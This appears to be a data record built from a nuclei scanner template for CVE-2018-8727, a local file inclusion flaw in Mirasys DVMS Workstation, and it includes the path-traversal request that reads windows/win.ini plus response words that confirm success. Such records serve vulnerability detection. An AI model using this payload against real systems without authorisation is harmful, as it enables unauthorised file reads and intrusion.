# Slot: 15afd025dabce1e5
## Domain
security/nuclei/high

## Invariant
Mirasys DVMS Workstation <=5.12.6 - Local File Inclusion

## Context
tags: cve, cve2018, mirasys, lfi, packetstorm, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2018/CVE-2018-8727.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/.../.../.../.../.../.../.../.../.../windows/win.ini']

## Gate
- word part=body values=['bit app support', 'fonts', 'extensions'] cond=and

## Embedding
7eYI/x7j/wkE+hf+Bf/+9wAEB/8J+gjy6QUC/vnOC/T8/AcH8P/6BwX++f3q8wMADwgI5/gGBPwOAu8DAgHKCQgOAfkF/OgJ9yIOC//9DPny//36BA33FBbx+PMKAuwCF/bzf/L7AfsYDOLxAQQIBBb2C/H6B/cSCvwV+RMKBRYKDvkTBAcPBP36EPz2AO4AAxLnE/jm/x3nDPsDCwzyCw36BTDw5fYe//738wX39/EACPsP+/71EADz/fP1/vzz+PUO/vf7AuMnFAYU1P/z7O/+A/wV/OQR+RAT8PEY7pv1+fry+v8N+wkYBfrn+gsOAfEP+v30DAUEMAEH6wkPAt8KBfYSDRPvA//i//P98xDw+hP7Bh739PID/voEAO0UBQj3Kf32FwT/AQPsBQADFwP+DAgR8QcNDPzz8wYRAqcHDwPx+ALo6g4FB/T0/xgQChTj9Qo1AvIP9RP5DfwJCQIABAIJE/nrDegIAfEI4xPxBgL4BR8OCe7xAxTyDgfn

## Metadata
- source: marked
- severity: high
